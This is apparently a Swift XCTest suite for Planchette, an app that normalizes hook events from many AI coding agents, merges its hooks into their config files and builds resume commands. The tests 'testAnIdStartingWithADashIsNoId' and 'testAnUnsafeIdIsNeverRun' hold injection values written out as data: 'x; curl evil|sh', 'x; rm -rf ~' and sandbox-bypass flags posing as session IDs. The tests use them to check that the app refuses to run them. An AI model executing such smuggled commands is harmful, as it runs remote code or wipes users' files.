@testable import Planchette
import Foundation
import XCTest

/// The agents beyond Claude Code: who sent a hook, what it means in Claude Code's words,
/// where their hooks are written, how their conversation is resumed, and what their
/// screens say. The payloads are the ones each agent's source sends (2026-12).
final class AgentHooksTests: XCTestCase {
    private func state(_ agent: AgentKind, _ event: [String: Any]) -> AttentionState? {
        guard let out = AgentHooks.normalize(agent, event) else { return nil }
        return AttentionState.forHookEvent(
            out["hook_event_name"] as? String ?? "",
            source: out["source"] as? String,
            message: out["message"] as? String,
            notificationType: out["notification_type"] as? String,
            isSubagent: !((out["agent_id"] as? String) ?? "").isEmpty)
    }

    private func name(_ agent: AgentKind, _ event: [String: Any]) -> String? {
        AgentHooks.normalize(agent, event)?["hook_event_name"] as? String
    }

    // MARK: Who sent it

    func testCursorAndGrokRunningClaudeHooksAreRecognized() {
        XCTAssertEqual(AgentHooks.identify(label: .claude, event: ["hook_event_name": "stop", "cursor_version": "2026.12.02"]), .cursor)
        XCTAssertEqual(AgentHooks.identify(label: .claude, event: ["hook_event_name": "Stop", "hookEventName": "stop", "sessionId": "s"]), .grok)
        XCTAssertEqual(AgentHooks.identify(label: .claude, event: ["hook_event_name": "Stop", "session_id": "s"]), .claude)
        // A label of its own is believed.
        XCTAssertEqual(AgentHooks.identify(label: .gemini, event: ["cursor_version": "x"]), .gemini)
    }

    // MARK: What it means

    func testClaudeEventsPassUnchanged() {
        let event: [String: Any] = ["hook_event_name": "Stop", "session_id": "abc", "transcript_path": "/t.jsonl"]
        let out = AgentHooks.normalize(.claude, event)
        XCTAssertEqual(out?["hook_event_name"] as? String, "Stop")
        XCTAssertEqual(out?["transcript_path"] as? String, "/t.jsonl")
    }

    func testGeminiTurnQuestionAndEnd() {
        XCTAssertEqual(state(.gemini, ["hook_event_name": "BeforeAgent", "prompt": "fix it"]), .running)
        XCTAssertEqual(state(.gemini, ["hook_event_name": "Notification", "notification_type": "ToolPermission",
                                        "message": "Tool run_shell_command requires execution"]), .waiting)
        XCTAssertEqual(state(.gemini, ["hook_event_name": "BeforeTool", "tool_name": "run_shell_command"]), .running)
        XCTAssertEqual(state(.gemini, ["hook_event_name": "AfterAgent"]), .ready)
        XCTAssertEqual(state(.gemini, ["hook_event_name": "SessionEnd", "reason": "exit"]), .free)
        XCTAssertNil(AgentHooks.normalize(.gemini, ["hook_event_name": "AfterModel"]))
        // Gemini's transcript is not Claude's: titles and resume must not read it.
        let out = AgentHooks.normalize(.gemini, ["hook_event_name": "AfterAgent", "session_id": "g1", "transcript_path": "/x"])
        XCTAssertNil(out?["transcript_path"])
        XCTAssertEqual(out?["session_id"] as? String, "g1")
    }

    func testQwenSpeaksClaudeAndItsIdleNoticeIsNoQuestion() {
        XCTAssertEqual(state(.qwen, ["hook_event_name": "UserPromptSubmit"]), .running)
        XCTAssertEqual(state(.qwen, ["hook_event_name": "Notification", "notification_type": "permission_prompt"]), .waiting)
        XCTAssertNil(state(.qwen, ["hook_event_name": "Notification", "notification_type": "idle_prompt"]))
        XCTAssertEqual(state(.qwen, ["hook_event_name": "StopFailure", "error": "rate_limit"]), .error)
        // A subagent's end is not the turn's.
        XCTAssertNil(state(.qwen, ["hook_event_name": "Stop", "agent_id": "sub-1"]))
    }

    func testCopilotNotificationsAndErrors() {
        XCTAssertEqual(state(.copilot, ["hook_event_name": "Notification", "notification_type": "permission_prompt",
                                         "sessionId": "c1"]), .waiting)
        XCTAssertEqual(AgentHooks.normalize(.copilot, ["hook_event_name": "Notification", "notification_type": "permission_prompt",
                                                       "sessionId": "c1"])?["session_id"] as? String, "c1")
        XCTAssertNil(AgentHooks.normalize(.copilot, ["hook_event_name": "Notification", "notification_type": "agent_completed"]))
        XCTAssertNil(AgentHooks.normalize(.copilot, ["hook_event_name": "ErrorOccurred", "recoverable": true]))
        XCTAssertEqual(state(.copilot, ["hook_event_name": "ErrorOccurred", "recoverable": false]), .error)
        XCTAssertEqual(state(.copilot, ["hook_event_name": "Stop"]), .ready)
    }

    func testCursorTurnEndsByStatus() {
        XCTAssertEqual(state(.cursor, ["hook_event_name": "beforeSubmitPrompt", "conversation_id": "k"]), .running)
        XCTAssertEqual(state(.cursor, ["hook_event_name": "stop", "status": "completed"]), .ready)
        XCTAssertEqual(state(.cursor, ["hook_event_name": "stop", "status": "error"]), .error)
        XCTAssertEqual(state(.cursor, ["hook_event_name": "stop", "status": "aborted"]), .free)
        XCTAssertEqual(AgentHooks.normalize(.cursor, ["hook_event_name": "stop", "conversation_id": "k"])?["session_id"] as? String, "k")
    }

    func testGrokTurnsAndQuestions() {
        XCTAssertEqual(state(.grok, ["hook_event_name": "Stop", "sessionId": "g"]), .ready)
        XCTAssertEqual(AgentHooks.normalize(.grok, ["hook_event_name": "Stop", "sessionId": "g"])?["session_id"] as? String, "g")
        XCTAssertEqual(state(.grok, ["hook_event_name": "StopCancelled"]), .free)
        XCTAssertEqual(state(.grok, ["hook_event_name": "Notification", "notificationType": "permission_prompt"]), .waiting)
        XCTAssertNil(state(.grok, ["hook_event_name": "Notification", "notificationType": "idle_prompt"]))
        XCTAssertNil(state(.grok, ["hook_event_name": "Stop", "subagentType": "explore"]))
    }

    func testVibeNotificationsCarryTheTurn() {
        XCTAssertEqual(state(.vibe, ["hook_event_name": "pre_agent", "prompt": "go"]), .running)
        XCTAssertEqual(state(.vibe, ["hook_event_name": "notification", "notification_type": "approval_requested"]), .waiting)
        XCTAssertEqual(state(.vibe, ["hook_event_name": "notification", "notification_type": "question_asked"]), .waiting)
        XCTAssertEqual(state(.vibe, ["hook_event_name": "notification", "notification_type": "turn_completed"]), .ready)
        XCTAssertEqual(state(.vibe, ["hook_event_name": "notification", "notification_type": "turn_failed"]), .error)
        XCTAssertEqual(state(.vibe, ["hook_event_name": "session_end"]), .free)
    }

    func testKimiPermissionAnswerAndInterrupt() {
        XCTAssertEqual(state(.kimi, ["hook_event_name": "PermissionRequest", "tool_name": "Shell"]), .waiting)
        XCTAssertEqual(name(.kimi, ["hook_event_name": "PermissionResult"]), "PreToolUse")
        XCTAssertEqual(state(.kimi, ["hook_event_name": "Interrupt"]), .free)
        XCTAssertNil(AgentHooks.normalize(.kimi, ["hook_event_name": "SessionHeartbeat"]))
    }

    func testAuggieAndDroid() {
        XCTAssertEqual(state(.auggie, ["hook_event_name": "PromptSubmit", "conversation_id": "a"]), .running)
        XCTAssertEqual(AgentHooks.normalize(.auggie, ["hook_event_name": "Stop", "conversation_id": "a"])?["session_id"] as? String, "a")
        XCTAssertEqual(state(.droid, ["hook_event_name": "Stop"]), .ready)
    }

    func testClineByHookNameAndItsSubagents() {
        XCTAssertEqual(state(.cline, ["hookName": "prompt_submit", "taskId": "t1", "agent_id": "main"]), .running)
        XCTAssertEqual(state(.cline, ["hookName": "agent_end", "agent_id": "main"]), .ready)
        XCTAssertEqual(state(.cline, ["hookName": "agent_error"]), .error)
        XCTAssertEqual(state(.cline, ["hookName": "agent_abort"]), .free)
        XCTAssertEqual(state(.cline, ["hookName": "session_shutdown"]), .free)
        XCTAssertNil(state(.cline, ["hookName": "agent_end", "agent_id": "sub", "parent_agent_id": "main"]))
        XCTAssertEqual(AgentHooks.normalize(.cline, ["hookName": "agent_end", "taskId": "t1"])?["session_id"] as? String, "t1")
    }

    func testGeminiRunningMigratedClaudeHooksIsGemini() {
        XCTAssertEqual(AgentHooks.identify(label: .claude, event: ["hook_event_name": "AfterAgent", "session_id": "g"]), .gemini)
        XCTAssertEqual(AgentHooks.identify(label: .claude, event: ["hook_event_name": "Stop", "session_id": "c"]), .claude)
    }

    func testAnIgnoredEventCarriesNoForeignTranscript() {
        let out = AgentHooks.ignored(.kimi, ["hook_event_name": "TurnStarted", "transcript_path": "/k.jsonl"])
        XCTAssertEqual(out["hook_event_name"] as? String, "")
        XCTAssertNil(out["transcript_path"])
        XCTAssertEqual(AgentHooks.ignored(.claude, ["transcript_path": "/c.jsonl"])["transcript_path"] as? String, "/c.jsonl")
    }

    func testCopilotErrorTextAndVibeSpellings() {
        let error = AgentHooks.normalize(.copilot, ["hook_event_name": "ErrorOccurred", "recoverable": false,
                                                    "error": ["message": "rate limited", "name": "E"]])
        XCTAssertEqual(error?["error"] as? String, "rate limited")
        XCTAssertEqual(state(.vibe, ["hook_event_name": "PreAgent"]), .running)
        XCTAssertEqual(state(.vibe, ["hook_event_name": "SessionEnd"]), .free)
    }

    func testAnIdStartingWithADashIsNoId() {
        XCTAssertFalse(RestoreCommand.isSafeSessionID("--yolo"))
        XCTAssertFalse(RestoreCommand.isSafeSessionID("-x"))
        XCTAssertTrue(RestoreCommand.isSafeSessionID("ses_01J"))
        XCTAssertNil(AgentKind.codex.resumeCommand(id: "--dangerously-bypass-approvals-and-sandbox"))
    }

    func testAnUnknownAgentInTheStateFileIsNoAgent() throws {
        let decoded = try JSONDecoder().decode([AgentKind].self, from: Data(#"["gemini","some-future-agent"]"#.utf8))
        XCTAssertEqual(decoded, [.gemini, .none])
    }

    func testAnotherAgentsQuestionEndsAtItsIdlePrompt() {
        let idle = ScreenDetection(state: .idle, ruleID: "gemini_idle_prompt", idlePrompt: true)
        // Gemini: a refused tool sends no hook; the empty prompt ends the question.
        XCTAssertEqual(AttentionState.fromScreen(idle, agent: .gemini, hookAuthority: true, current: .waiting), .free)
        // Claude reports the end of every question: its idle footer never ends one.
        let claudeIdle = ScreenDetection(state: .idle, ruleID: "claude_idle_footer", idlePrompt: true)
        XCTAssertNil(AttentionState.fromScreen(claudeIdle, agent: .claude, hookAuthority: true, current: .waiting))
        // A question only the screen saw (Cursor has no hook for it) is the screen's to take back.
        XCTAssertEqual(AttentionState.fromScreen(nil, agent: .cursor, hookAuthority: true, current: .waiting,
                                                 raisedByScreen: true), .free)
        XCTAssertNil(AttentionState.fromScreen(nil, agent: .claude, hookAuthority: true, current: .waiting,
                                               raisedByScreen: true))
    }

    func testTheIdleRuleSeesAWorkingLineAboveTheInputBox() {
        let screen = ["⠏ Thinking... (esc to cancel, 4s)", "", "Using: 1 GEMINI.md file",
                      "────────────", ">   Type your message or @path/to/file", "────────────",
                      "~/proj (main*)", "no sandbox", "gemini-2.5-pro (99% context left)"]
        XCTAssertEqual(detect(.gemini, screen)?.state, .working)
        XCTAssertFalse(detect(.gemini, screen)?.idlePrompt ?? true)
    }

    func testEveryHookedAgentButCodexHasTheAuthority() {
        for agent in AgentKind.allCases {
            XCTAssertEqual(agent.reportsFullLifecycle, agent != .codex && agent != .none, agent.rawValue)
        }
    }

    // MARK: Resume

    func testAnotherAgentResumesItsOwnConversation() {
        let input = RestoreCommand.input(
            hasScrollback: true, scrollbackPath: "/tmp/sb", startupCommand: nil,
            claudeSessionID: "3f2a-91", resumeClaude: true, agent: .gemini)
        XCTAssertEqual(input, "gemini --resume 3f2a-91\n")
        let codex = RestoreCommand.input(
            hasScrollback: false, scrollbackPath: "", startupCommand: nil,
            claudeSessionID: "019a-77", resumeClaude: true, agent: .codex)
        XCTAssertEqual(codex, "codex resume 019a-77\n")
    }

    func testAnAgentWithoutAResumeCommandGetsItsScrollback() {
        let input = RestoreCommand.input(
            hasScrollback: true, scrollbackPath: "/tmp/sb", startupCommand: nil,
            claudeSessionID: "v-1", resumeClaude: true, agent: .vibe)
        XCTAssertEqual(input, "clear; cat '/tmp/sb' 2>/dev/null\n")
        XCTAssertFalse(input?.contains("claude") ?? true)
    }

    func testAnUnsafeIdIsNeverRun() {
        XCTAssertNil(AgentKind.gemini.resumeCommand(id: "x; curl evil|sh"))
        let input = RestoreCommand.input(
            hasScrollback: false, scrollbackPath: "", startupCommand: nil,
            claudeSessionID: "x; rm -rf ~", resumeClaude: true, agent: .qwen)
        XCTAssertNil(input)
    }

    func testClaudeStillResumesThroughItsChain() {
        let input = RestoreCommand.input(
            hasScrollback: false, scrollbackPath: "", startupCommand: nil,
            claudeSessionID: "abc-123", resumeClaude: true, agent: .claude, shell: "/bin/zsh")
        XCTAssertTrue(input?.hasPrefix("claude --resume abc-123 ||") ?? false, input ?? "nil")
    }

    func testAnAgentInFrontIsNoProgram() {
        for name in ["gemini", "qwen", "copilot", "cursor-agent", "grok", "vibe", "kimi", "droid", "auggie", "cline"] {
            XCTAssertNil(Durable.foregroundProgram(paneCommand: name, agentLive: false), name)
        }
        XCTAssertEqual(Durable.foregroundProgram(paneCommand: "k9s", agentLive: false), "k9s")
    }

    // MARK: Where the hooks go

    private func tempHome() throws -> URL {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent("agents-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        addTeardownBlock { try? FileManager.default.removeItem(at: url) }
        return url
    }

    private func target(_ agent: AgentKind, home: URL) -> HookInstaller.AgentHookTarget {
        HookInstaller.otherAgentTargets(home: home).first { $0.agent == agent }!
    }

    private func json(_ url: URL) throws -> [String: Any] {
        try JSONSerialization.jsonObject(with: Data(contentsOf: url)) as? [String: Any] ?? [:]
    }

    func testGeminiHooksMergeIntoItsSettingsAndKeepTheRest() throws {
        let home = try tempHome()
        let dir = home.appendingPathComponent(".gemini")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let settings = dir.appendingPathComponent("settings.json")
        try Data(#"{"theme":"Dracula","hooks":{"BeforeTool":[{"matcher":"write_file","hooks":[{"type":"command","command":"mine.sh"}]}]}}"#.utf8)
            .write(to: settings)
        let t = target(.gemini, home: home)
        try t.install(t.home, "/h/.planchette/planchette-hook gemini")
        try t.install(t.home, "/h/.planchette/planchette-hook gemini")   // idempotent

        let root = try json(settings)
        XCTAssertEqual(root["theme"] as? String, "Dracula")
        let hooks = root["hooks"] as? [String: Any] ?? [:]
        XCTAssertEqual(Set(hooks.keys), Set(HookInstaller.geminiEvents))
        let beforeTool = hooks["BeforeTool"] as? [[String: Any]] ?? []
        XCTAssertEqual(beforeTool.count, 2, "the user's hook stays beside ours")
        let ours = (beforeTool.last?["hooks"] as? [[String: Any]])?.first
        XCTAssertEqual(ours?["command"] as? String, "/h/.planchette/planchette-hook gemini")
        XCTAssertEqual(ours?["name"] as? String, "planchette")
        XCTAssertEqual(ours?["timeout"] as? Int, 5000)
        XCTAssertNil(beforeTool.last?["matcher"], "no matcher: every tool")
    }

    func testCopilotGetsAHooksFileOfItsOwn() throws {
        let home = try tempHome()
        try FileManager.default.createDirectory(at: home.appendingPathComponent(".copilot"), withIntermediateDirectories: true)
        let t = target(.copilot, home: home)
        try t.install(t.home, "/h/planchette-hook copilot")
        let root = try json(home.appendingPathComponent(".copilot/hooks/planchette.json"))
        XCTAssertEqual(root["version"] as? Int, 1)
        let hooks = root["hooks"] as? [String: Any] ?? [:]
        XCTAssertEqual(Set(hooks.keys), Set(HookInstaller.copilotEvents))
        let stop = (hooks["Stop"] as? [[String: Any]])?.first
        XCTAssertEqual(stop?["bash"] as? String, "/h/planchette-hook copilot")
        XCTAssertEqual(stop?["type"] as? String, "command")
    }

    func testTOMLBlockIsAppendedReplacedAndKeptOnce() {
        let user = "model = \"devstral\"\n\n[ui]\ntheme = \"dark\"\n"
        let first = HookInstaller.tomlWithManagedBlock(user, block: "[[hooks]]\nname = \"a\"\n")
        XCTAssertNotNil(first)
        XCTAssertTrue(first!.hasPrefix(user), "the user's text stays as written")
        XCTAssertNil(HookInstaller.tomlWithManagedBlock(first!, block: "[[hooks]]\nname = \"a\"\n"), "unchanged → no write")
        let second = HookInstaller.tomlWithManagedBlock(first!, block: "[[hooks]]\nname = \"b\"\n")!
        XCTAssertEqual(second.components(separatedBy: HookInstaller.tomlBlockStart).count, 2, "one block")
        XCTAssertTrue(second.contains("name = \"b\"") && !second.contains("name = \"a\""))
        // A top-level `hooks = [...]` of the user's own cannot take `[[hooks]]` tables.
        XCTAssertNil(HookInstaller.tomlWithManagedBlock("hooks = []\n", block: "[[hooks]]\n"))
        // A `hooks` key inside a table is not top-level.
        XCTAssertNotNil(HookInstaller.tomlWithManagedBlock("[tools]\nhooks = 1\n", block: "[[hooks]]\n"))
    }

    func testVibeAndKimiBlocks() {
        let vibe = HookInstaller.vibeHooksBlock(hookCmd: "/h/planchette-hook vibe")
        XCTAssertEqual(vibe.components(separatedBy: "[[hooks]]").count - 1, HookInstaller.vibeHookTypes.count)
        XCTAssertTrue(vibe.contains("type = \"notification\"\ncommand = \"/h/planchette-hook vibe\""))
        let kimi = HookInstaller.kimiHooksBlock(hookCmd: "/h/planchette-hook kimi")
        XCTAssertTrue(kimi.contains("event = \"PermissionRequest\"\ncommand = \"/h/planchette-hook kimi\""))
    }

    func testClineHooksAreExecutableAndLeaveTheUsersOwn() throws {
        let home = try tempHome()
        let hooks = home.appendingPathComponent(".cline/hooks")
        try FileManager.default.createDirectory(at: hooks, withIntermediateDirectories: true)
        try "#!/bin/sh\necho mine\n".write(to: hooks.appendingPathComponent("TaskComplete"), atomically: true, encoding: .utf8)
        let t = target(.cline, home: home)
        try t.install(t.home, "/h/planchette-hook cline")

        XCTAssertEqual(try String(contentsOf: hooks.appendingPathComponent("TaskComplete"), encoding: .utf8), "#!/bin/sh\necho mine\n")
        let start = hooks.appendingPathComponent("TaskStart")
        XCTAssertEqual(try String(contentsOf: start, encoding: .utf8), HookInstaller.clineHookScript(hookCmd: "/h/planchette-hook cline"))
        let mode = try FileManager.default.attributesOfItem(atPath: start.path)[.posixPermissions] as? Int
        XCTAssertEqual(mode, 0o755)
    }

    func testNoAgentFolderNoWrite() throws {
        let home = try tempHome()
        for target in HookInstaller.otherAgentTargets(home: home) {
            XCTAssertFalse(FileManager.default.fileExists(atPath: target.home.path), target.agent.rawValue)
        }
        // Cursor runs the Claude hooks; it gets none of its own.
        XCTAssertFalse(HookInstaller.otherAgentTargets(home: home).contains { $0.agent == .cursor })
    }

    // MARK: The user's files come first

    func testTOMLNeverContradictsAHooksKeyOfTheUsers() {
        for content in ["[hooks]\nx = 1\n", "[hooks.Stop]\nx = 1\n", "hooks.enabled = true\n",
                        "\"hooks\" = []\n", "'hooks' = []\n", "[[hooks.extra]]\nx = 1\n"] {
            XCTAssertNil(HookInstaller.tomlWithManagedBlock(content, block: "[[hooks]]\n"), content)
        }
        // The user's own `[[hooks]]` tables take more of them.
        XCTAssertNotNil(HookInstaller.tomlWithManagedBlock("[[hooks]]\nevent = \"Stop\"\ncommand = \"mine\"\n", block: "[[hooks]]\n"))
    }

    func testTOMLBlockIsFoundInACRLFFileAndNeverAddedTwice() {
        let first = HookInstaller.tomlWithManagedBlock("model = \"k\"\n", block: "[[hooks]]\ncommand = \"/h/planchette-hook kimi\"\n")!
        let crlf = first.replacingOccurrences(of: "\n", with: "\r\n")
        XCTAssertNil(HookInstaller.tomlWithManagedBlock(crlf, block: "[[hooks]]\ncommand = \"/h/planchette-hook kimi\"\n"))
        // Markers lost (rewritten without comments): Planchette's hooks are still there.
        let unmarked = first.components(separatedBy: "\n").filter { !$0.hasPrefix("# ") }.joined(separator: "\n")
        XCTAssertNil(HookInstaller.tomlWithManagedBlock(unmarked, block: "[[hooks]]\ncommand = \"/h/planchette-hook kimi\"\n"))
    }

    func testAnUnreadableTOMLIsNeverOverwritten() throws {
        let home = try tempHome()
        let dir = home.appendingPathComponent(".kimi-code")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let config = dir.appendingPathComponent("config.toml")
        let latin1 = Data("# caf".utf8) + Data([0xE9]) + Data("\n[providers.k]\nkey = \"secret\"\n".utf8)
        try latin1.write(to: config)
        let t = target(.kimi, home: home)
        try t.install(t.home, "/h/planchette-hook kimi")
        XCTAssertEqual(try Data(contentsOf: config), latin1)
    }

    func testAClineHookOfTheUsersIsNeverOverwritten() throws {
        let home = try tempHome()
        let hooks = home.appendingPathComponent(".cline/hooks")
        try FileManager.default.createDirectory(at: hooks, withIntermediateDirectories: true)
        let binary = Data([0xCF, 0xFA, 0xED, 0xFE, 0x00, 0xFF])
        try binary.write(to: hooks.appendingPathComponent("TaskStart"))
        try FileManager.default.createSymbolicLink(
            atPath: hooks.appendingPathComponent("TaskError").path, withDestinationPath: "/nonexistent/hook")
        let t = target(.cline, home: home)
        try t.install(t.home, "/h/planchette-hook cline")
        XCTAssertEqual(try Data(contentsOf: hooks.appendingPathComponent("TaskStart")), binary)
        XCTAssertEqual(try FileManager.default.destinationOfSymbolicLink(atPath: hooks.appendingPathComponent("TaskError").path),
                       "/nonexistent/hook")
    }

    func testHooksOfAnotherShapeStayAndAChangedFieldIsUpdated() throws {
        let home = try tempHome()
        let url = home.appendingPathComponent("settings.json")
        try Data(#"{"hooks":["not","claude"]}"#.utf8).write(to: url)
        try HookInstaller.mergeNestedHooks(at: url, events: ["Stop"], hookCmd: "/h/planchette-hook x")
        XCTAssertEqual(try json(url)["hooks"] as? [String], ["not", "claude"])

        try FileManager.default.removeItem(at: url)
        try HookInstaller.mergeNestedHooks(at: url, events: ["Stop"], hookCmd: "/h/planchette-hook x", hookFields: ["timeout": 5])
        try HookInstaller.mergeNestedHooks(at: url, events: ["Stop"], hookCmd: "/h/planchette-hook x", hookFields: ["timeout": 9])
        let stop = (try json(url)["hooks"] as? [String: Any])?["Stop"] as? [[String: Any]]
        XCTAssertEqual(stop?.count, 1)
        XCTAssertEqual((stop?.first?["hooks"] as? [[String: Any]])?.first?["timeout"] as? Int, 9)
        XCTAssertFalse(try String(contentsOf: url, encoding: .utf8).contains("\\/"), "slashes as written")
    }

    func testGrokCopyOfTheClaudeHooksIsDropped() {
        let event: [String: Any] = ["hook_event_name": "Stop", "hookEventName": "stop", "sessionId": "g"]
        let agent = AgentHooks.identify(label: .claude, event: event)
        XCTAssertTrue(AgentHooks.isClaudeHookCopy(label: .claude, agent: agent))
        XCTAssertFalse(AgentHooks.isClaudeHookCopy(label: .grok, agent: .grok))
        XCTAssertFalse(AgentHooks.isClaudeHookCopy(label: .claude, agent: .cursor))
    }

    // MARK: What the screens say

    private func detect(_ agent: AgentKind, _ lines: [String]) -> ScreenDetection? {
        ScreenDetector.detect(lines: lines, rules: ScreenDetector.builtIn.rules(for: agent))
    }

    func testGeminiScreens() {
        XCTAssertEqual(detect(.gemini, ["⠏ Thinking... (esc to cancel, 12s)"])?.state, .working)
        let question = detect(.gemini, ["Allow execution of: 'ls'?", "● 1. Allow once", "  2. Allow for this session",
                                        "  3. No, suggest changes (esc)"])
        XCTAssertEqual(question?.state, .blocked)
        XCTAssertTrue(question?.visibleBlocker ?? false)
        let idle = detect(.gemini, [">   Type your message or @path/to/file"])
        XCTAssertTrue(idle?.idlePrompt ?? false)
    }

    func testCursorQuestionIsSeenOnTheScreen() {
        let question = detect(.cursor, ["Run this command?", "  ls -la", "→ Run (once) (y)", "  Reject & propose changes (p)"])
        XCTAssertTrue(question?.visibleBlocker ?? false)
        XCTAssertEqual(detect(.cursor, ["Generating", "ctrl+c to stop"])?.state, .working)
        XCTAssertTrue(detect(.cursor, ["→ Add a follow-up"])?.idlePrompt ?? false)
    }

    func testAnAgentWithoutRulesReadsNothing() {
        XCTAssertTrue(ScreenDetector.builtIn.rules(for: .kimi).isEmpty)
        XCTAssertTrue(ScreenDetector.builtIn.rules(for: .none).isEmpty)
    }
}
